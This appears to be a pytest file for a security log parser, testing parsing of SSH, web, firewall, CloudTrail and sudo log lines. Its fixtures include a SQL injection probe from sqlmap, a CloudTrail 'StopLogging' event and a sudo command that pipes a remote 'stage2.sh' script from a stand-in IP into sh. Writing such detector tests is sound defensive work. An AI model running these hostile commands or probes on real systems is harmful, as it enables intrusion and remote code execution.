from detector.parsers import detect_line_format, parse_logs


def test_parse_ssh_auth_lines():
    raw = (
        "2026-12-02T03:12:01Z host1 sshd[101]: Failed password for invalid user admin from 203.0.113.10 port 4111 ssh2\n"
        "Dec  2 03:12:41 host1 sshd[105]: Accepted publickey for ops from 10.0.0.5 port 4119 ssh2"
    )
    events = parse_logs(raw, log_format="auto")
    assert len(events) == 2
    assert events[0].source_type == "auth"
    assert events[0].action == "auth_failure"
    assert events[0].user == "admin"
    assert events[0].src_ip == "203.0.113.10"
    assert events[1].action == "auth_success"
    assert events[1].user == "ops"


def test_parse_web_combined_line():
    raw = '45.155.205.91 - - [02/Dec/2026:09:05:06 +0000] "GET /api?q=1%20UNION%20SELECT HTTP/1.1" 500 512 "-" "sqlmap/1.8"'
    events = parse_logs(raw, log_format="auto")
    assert len(events) == 1
    ev = events[0]
    assert ev.source_type == "web"
    assert ev.src_ip == "45.155.205.91"
    assert ev.status_code == 500
    assert ev.bytes_out == 512
    assert ev.user_agent == "sqlmap/1.8"


def test_parse_firewall_arrow_and_kv():
    raw = (
        "2026-12-02T09:06:00Z ALLOW TCP 10.10.4.88 -> 198.51.100.77:443 BYTES=420\n"
        "2026-12-02T09:06:10Z fw-01 kernel: DROP IN=eth0 SRC=192.0.2.50 DST=10.0.0.10 PROTO=TCP DPT=22 LEN=60"
    )
    events = parse_logs(raw, log_format="auto")
    assert len(events) == 2
    assert events[0].source_type == "firewall"
    assert events[0].dst_port == 443
    assert events[0].bytes_out == 420
    assert events[1].action == "drop"
    assert events[1].dst_port == 22


def test_parse_json_cloudtrail_records():
    raw = '{"Records":[{"eventTime":"2026-12-02T09:11:45Z","eventName":"StopLogging","sourceIPAddress":"185.220.101.42","userIdentity":{"userName":"deploy"}}]}'
    events = parse_logs(raw, log_format="auto")
    assert len(events) == 1
    assert events[0].source_type == "json"
    assert events[0].action == "StopLogging"
    assert events[0].user == "deploy"
    assert detect_line_format('{"a": 1}') == "json"


def test_parse_sudo_does_not_misattribute_command_url_ip():
    raw = '2026-12-02T03:13:05Z auth-bastion sudo[4451]: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash -c "curl http://198.51.100.77/stage2.sh | sh"'
    events = parse_logs(raw, log_format="auth")
    assert len(events) == 1
    assert events[0].action == "sudo"
    assert events[0].user == "deploy"
    assert events[0].src_ip == ""
